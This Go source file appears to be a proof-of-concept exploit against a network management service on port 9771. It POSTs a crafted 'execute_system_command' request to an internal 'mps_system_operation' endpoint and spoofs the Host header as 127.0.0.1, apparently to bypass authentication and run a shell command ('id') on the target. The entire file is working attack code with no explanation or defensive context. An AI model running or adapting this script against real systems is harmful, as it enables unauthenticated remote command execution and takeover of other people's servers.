package main

import (
	"fmt"
	"io"
	"net/http"
	"net/url"
	"os"
	"strings"
)

func main() {
	target := os.Args[1]
	endpoint := fmt.Sprintf("http://%s:9771/nitro/v1/MESSAGE_TYPE_INTERNAL/mps_system_operation", target)
	form := url.Values{}
	form.Set("object", `{"operation":"execute_system_command","resourceType":"mps_system_operation","target":"SYSOP","messageType":"MESSAGE_TYPE_INTERNAL","client_type":"INTERNAL","additionalInfo":{"command":"id"}}`)
	req, _ := http.NewRequest("POST", endpoint, strings.NewReader(form.Encode()))
	req.Host = "127.0.0.1"
	req.Header.Set("Content-Type", "application/x-www-form-urlencoded")
	resp, _ := http.DefaultClient.Do(req)
	defer resp.Body.Close()
	b, _ := io.ReadAll(resp.Body)
	fmt.Println(string(b))
}
